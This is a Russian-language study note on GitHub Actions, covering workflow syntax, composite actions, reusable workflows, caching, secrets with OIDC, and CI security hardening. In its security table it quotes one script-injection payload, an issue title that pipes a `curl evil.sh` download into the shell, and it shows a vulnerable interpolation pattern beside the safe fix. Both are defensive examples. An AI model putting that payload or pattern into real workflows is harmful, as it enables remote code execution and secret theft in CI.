# GitHub Actions

CI/CD, встроенный в GitHub: YAML-файлы в `.github/workflows/` описывают, что запускать и на какое событие.
Мне это нужно, чтобы примеры в репозитории проверялись сами, и чтобы не открыть через CI дыру в репозиторий и облако.

Примеры ниже ссылаются на рабочие файлы этого репозитория:

- [examples.yml](../.github/workflows/examples.yml) — CI для всех `examples/`;
- [learn-github-actions.yml](../.github/workflows/learn-github-actions.yml) — минимальный workflow;
- [workflow-with-actions.yml](../.github/workflows/workflow-with-actions.yml) и [create-output/action.yml](../.github/actions/create-output/action.yml) — свой composite action и артефакты.

Версии actions указаны на момент написания (`checkout@v4`, `setup-node@v4`, `upload-artifact@v4`). У части из них уже вышли новые мажорные версии, перед копированием проверяю релизы.

## Анатомия workflow

```text
workflow (файл .yml)
└── on: события-триггеры
└── jobs: задачи, по умолчанию идут параллельно, каждая на своей машине (runner)
    └── steps: шаги внутри задачи, идут по очереди на одной машине
        ├── uses: готовый action
        └── run: команда shell
```

| Ключ | Что делает | Где в репозитории |
|---|---|---|
| `on` | события: `push`, `pull_request`, `workflow_dispatch` (кнопка в UI), `schedule` (cron), `workflow_call` | `examples.yml`: push в `main`, PR и ручной запуск; учебные — только `workflow_dispatch` |
| `jobs.<id>.runs-on` | на какой машине: `ubuntu-latest`, `windows-latest`, `macos-latest` или self-hosted | все файлы |
| `steps` | `uses:` для action, `run:` для команды; `id:` нужен, чтобы читать outputs шага | `workflow-with-actions.yml` |
| `needs` | порядок и зависимость между jobs; job получает outputs предыдущей через `needs.<id>.outputs` | job `read` ждёт `build` |
| `strategy.matrix` | одна job размножается по комбинациям параметров | `examples.yml`, job `python`: каталог и зависимости через `include` |
| `concurrency` | не больше одного запуска в группе; `cancel-in-progress` отменяет старый | в репозитории нет, пример ниже |
| `permissions` | права `GITHUB_TOKEN` для workflow или job | учебные workflow: `contents: read` |
| `env`, `working-directory`, `if`, `timeout-minutes` | переменные, рабочая папка, условие, таймаут | `examples.yml`: `working-directory: ${{ matrix.dir }}` |

Matrix из `examples.yml` (сокращено):

```yaml
jobs:
  python:
    runs-on: ubuntu-latest
    strategy:
      fail-fast: false          # падение одного примера не отменяет остальные
      matrix:
        include:
          - dir: web/backend/examples/fastapi_basics
            deps: fastapi httpx python-multipart
          - dir: math/examples
            deps: ""
    steps:
      - uses: actions/checkout@v4
      - uses: astral-sh/setup-uv@v6
      - working-directory: ${{ matrix.dir }}
        run: uv run --no-project --with pytest pytest -q
```

Concurrency и минимальные права для PR-сборки:

```yaml
on: pull_request

permissions:
  contents: read

concurrency:
  group: ${{ github.workflow }}-${{ github.ref }}
  cancel-in-progress: true   # новый пуш в PR отменяет устаревшую сборку
```

> **Ловушка.** В YAML 1.1 ключ `on` — это булево `true`. PyYAML так и читает: `yaml.safe_load` вернул мне `{'name': ..., True: ..., 'jobs': ...}`. GitHub понимает `on` правильно, но свои скрипты, которые парсят workflow, нужно писать с учётом этого.

## Типы actions

Action — переиспользуемый шаг. Тип задаётся в `runs.using` файла `action.yml`.

| | Composite | JavaScript | Docker |
|---|---|---|---|
| `runs.using` | `composite` | `node20` / `node24` | `docker` |
| Из чего состоит | список шагов `run` и `uses` | код на JS/TS, собранный в один файл (`dist/index.js`) | `Dockerfile` или готовый образ |
| ОС раннера | любая | любая | только Linux |
| Скорость старта | быстро | быстро | медленно: сборка или скачивание образа |
| Когда брать | склеить несколько shell-команд и чужих actions | логика сложнее shell, работа с API GitHub через `@actions/toolkit` | нужны конкретные системные зависимости |

Composite action из репозитория ([create-output/action.yml](../.github/actions/create-output/action.yml)):

```yaml
name: "Create output file"
inputs:
  output-path:
    default: "workflow/results/output.log"
outputs:
  results-file:
    value: ${{ steps.create.outputs.path }}   # у composite выход берётся из шага
runs:
  using: "composite"
  steps:
    - id: create
      shell: bash                              # в composite shell обязателен
      env:
        OUTPUT_PATH: ${{ inputs.output-path }}
      run: |
        bash "$GITHUB_WORKSPACE/workflow/scripts/create_output.sh" "$OUTPUT_PATH"
        echo "path=$OUTPUT_PATH" >> "$GITHUB_OUTPUT"
```

Вызов из [workflow-with-actions.yml](../.github/workflows/workflow-with-actions.yml):

```yaml
steps:
  - uses: actions/checkout@v4                  # без checkout локального action нет на диске
  - id: create
    uses: ./.github/actions/create-output       # путь до папки с action.yml
  - uses: actions/upload-artifact@v4
    with:
      name: output-log-file
      path: ${{ steps.create.outputs.results-file }}
```

> **Ловушка.** В action нельзя писать `jobs:`: это ключ workflow, а не action. Раньше в этом репозитории лежал такой «action» с `jobs:` внутри, и он не работал. Action описывает `runs:`, а jobs и runners выбирает вызывающий workflow.

## Reusable workflows

Composite action переиспользует шаги внутри одной job. Reusable workflow переиспользует целые jobs: со своими `runs-on`, matrix и секретами.

```yaml
# .github/workflows/test.yml — вызываемый
on:
  workflow_call:
    inputs:
      python-version:
        type: string
        default: "3.13"
    secrets:
      PYPI_TOKEN:
        required: false

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: echo "python ${{ inputs.python-version }}"
```

```yaml
# вызывающий workflow
jobs:
  call-tests:
    uses: ./.github/workflows/test.yml         # или owner/repo/.github/workflows/test.yml@<sha>
    with:
      python-version: "3.12"
    secrets: inherit                            # передать все секреты; лучше перечислить явно
```

| | Composite action | Reusable workflow |
|---|---|---|
| Что переиспользует | шаги | jobs целиком |
| Где вызывается | `steps[].uses` | `jobs.<id>.uses` |
| Свой runner и matrix | нет, работает внутри чужой job | да |
| Секреты | только через `inputs` | через `secrets:` или `secrets: inherit` |
| Логи | одним шагом | отдельными jobs |

## Артефакты и кэш

| | Артефакты | Кэш |
|---|---|---|
| Зачем | передать результат между jobs или скачать после запуска: отчёты, бинарники, логи | ускорить повторные запуски: зависимости, `~/.cargo`, `node_modules` |
| Actions | `actions/upload-artifact`, `actions/download-artifact` | `actions/cache` или встроенный кэш в `setup-*` |
| Область видимости | один запуск workflow (и скачивание из UI/API) | между запусками, по ключу; ветка видит свой кэш и кэш default-ветки |
| Срок жизни | по умолчанию 90 дней, `retention-days` уменьшает | удаляется, если не использовался 7 дней; лимит на репозиторий 10 ГБ |
| Если не нашлось | download падает | шаг идёт дальше, `cache-hit` = `false` |

В `examples.yml` кэш для Rust ставит `Swatinem/rust-cache@v2`. В `workflow-with-actions.yml` job `build` загружает артефакт, а job `read` скачивает его через `needs`.

> **Ловушка.** `upload-artifact@v2` и `@v3` больше не работают: GitHub отключил их 30 января 2025 года. В v4 артефакт с тем же именем нельзя загрузить в одном запуске дважды, а файлы из скрытых папок (`.*`) по умолчанию не попадают в артефакт.

## Секреты и OIDC

- Секреты задаются в настройках репозитория, окружения (environment) или организации и читаются как `${{ secrets.NAME }}`. В логах значения маскируются `***`, но только если секрет выведен целиком: base64 от секрета не замаскируется.
- В workflow из форка (`pull_request` из чужого форка) секреты не передаются, а `GITHUB_TOKEN` только на чтение.
- Environment с protection rules (ручное подтверждение, только ветка `main`) защищает секреты деплоя.

OIDC вместо долгоживущих ключей облака: GitHub выдаёт job короткоживущий JWT, облако проверяет его claims (`repo`, `ref`, `environment`) и выдаёт временные креды. Ключ доступа в секретах не хранится вообще.

```yaml
permissions:
  id-token: write      # разрешить запросить OIDC-токен
  contents: read

jobs:
  deploy:
    runs-on: ubuntu-latest
    environment: production
    steps:
      - uses: aws-actions/configure-aws-credentials@v4
        with:
          role-to-assume: arn:aws:iam::123456789012:role/deploy
          aws-region: eu-central-1
```

> **Ловушка.** Доверие в облаке нужно ограничивать по claim `sub` точно: `repo:owner/repo:environment:production`, а не `repo:owner/*`. Иначе роль сможет взять любой workflow из любой ветки, в том числе запущенный из PR.

## Безопасность

| Риск | Что происходит | Что делать |
|---|---|---|
| `pull_request_target` | workflow идёт в контексте базового репозитория: с секретами и токеном на запись. Если в нём сделать checkout кода из PR и запустить сборку или тесты, код атакующего получит эти секреты («pwn request») | для сборки и тестов PR использовать `pull_request`; в `pull_request_target` не запускать код из PR; то же касается `workflow_run` |
| Плавающие версии actions | тег `@v4` можно переставить на другой коммит. В марте 2025 так скомпрометировали `tj-actions/changed-files`: теги переписали на коммит, который печатал секреты в лог | пиннить сторонние actions по полному SHA коммита с комментарием версии; обновлять через Dependabot |
| Широкий `GITHUB_TOKEN` | при старых настройках репозитория токен получает права на запись во всё | на уровне workflow `permissions: contents: read` (или `{}`), job добавляет только нужное |
| Script injection | `${{ }}` подставляется в текст скрипта до запуска shell. Заголовок issue `"; curl evil.sh \| sh; #` превращается в команду | недоверенные значения передавать через `env:` и читать как `"$VAR"` |
| Self-hosted runner в публичном репозитории | PR из форка выполнит код на моей машине и оставит там что угодно | в публичных репозиториях использовать hosted runners |
| Отравление кэша | job с недоверенным кодом пишет в кэш, который потом восстанавливает релизная сборка | не делить ключи кэша между PR-сборками и релизом |

Script injection на примере:

```yaml
# Плохо: заголовок issue становится частью bash-скрипта
- run: echo "New issue: ${{ github.event.issue.title }}"

# Хорошо: заголовок приходит как данные в переменной окружения
- env:
    TITLE: ${{ github.event.issue.title }}
  run: echo "New issue: $TITLE"
```

Недоверенные поля — всё, что пишет пользователь: `github.event.issue.title`, `.body`, `github.event.pull_request.title`, `.head.ref` (имя ветки), `github.event.comment.body`, `github.head_ref`, сообщения коммитов.

Пиннинг по SHA:

```yaml
# тег можно переставить, SHA коммита — нет
- uses: actions/checkout@<полный-40-символьный-sha> # v4.x.y
```

Как с этим в моём репозитории:

- `examples.yml` запускается на `pull_request`, а не на `pull_request_target`, поэтому PR из форка не получит секретов.
- `${{ matrix.dir }}` и `${{ matrix.deps }}` подставляются в `run:`, но значения задаёт сам файл workflow, а не пользователь, поэтому инъекции нет.
- Actions в репозитории указаны по тегам (`@v4`, `@v6`), не по SHA. Для учебного репозитория без секретов это допустимый компромисс; в рабочем проекте я бы пиннил по SHA.
- В `examples.yml` нет блока `permissions`, поэтому права токена берутся из настроек репозитория. В учебных workflow стоит явный `contents: read`.

## Проверка

YAML проверяю так (проверяет только синтаксис, не схему GitHub Actions):

```bash
uv run --no-project --with pyyaml python -c "
import sys, yaml
for f in sys.argv[1:]:
    yaml.safe_load(open(f)); print('ok', f)
" .github/actions/create-output/action.yml .github/workflows/*.yml
```

Схему, выражения `${{ }}` и shellcheck для `run:` проверяет [actionlint](https://github.com/rhysd/actionlint): `brew install actionlint && actionlint`. В этот раз я его не запускал ⚠️ не проверено actionlint.

## Источники

- [Workflow syntax for GitHub Actions](https://docs.github.com/en/actions/writing-workflows/workflow-syntax-for-github-actions)
- [Metadata syntax for GitHub Actions (action.yml)](https://docs.github.com/en/actions/sharing-automations/creating-actions/metadata-syntax-for-github-actions)
- [Reusing workflows](https://docs.github.com/en/actions/sharing-automations/reusing-workflows)
- [Caching dependencies](https://docs.github.com/en/actions/writing-workflows/choosing-what-your-workflow-does/caching-dependencies-to-speed-up-workflows)
- [Deprecation notice: v3 of the artifact actions](https://github.blog/changelog/2024-04-16-deprecation-notice-v3-of-the-artifact-actions/)
- [Security hardening for GitHub Actions](https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions)
- [About security hardening with OpenID Connect](https://docs.github.com/en/actions/security-for-github-actions/security-hardening-your-deployments/about-security-hardening-with-openid-connect)
- [Keeping your GitHub Actions and workflows secure: preventing pwn requests (GitHub Security Lab)](https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/)
- [CVE-2025-30066: tj-actions/changed-files](https://nvd.nist.gov/vuln/detail/CVE-2025-30066)
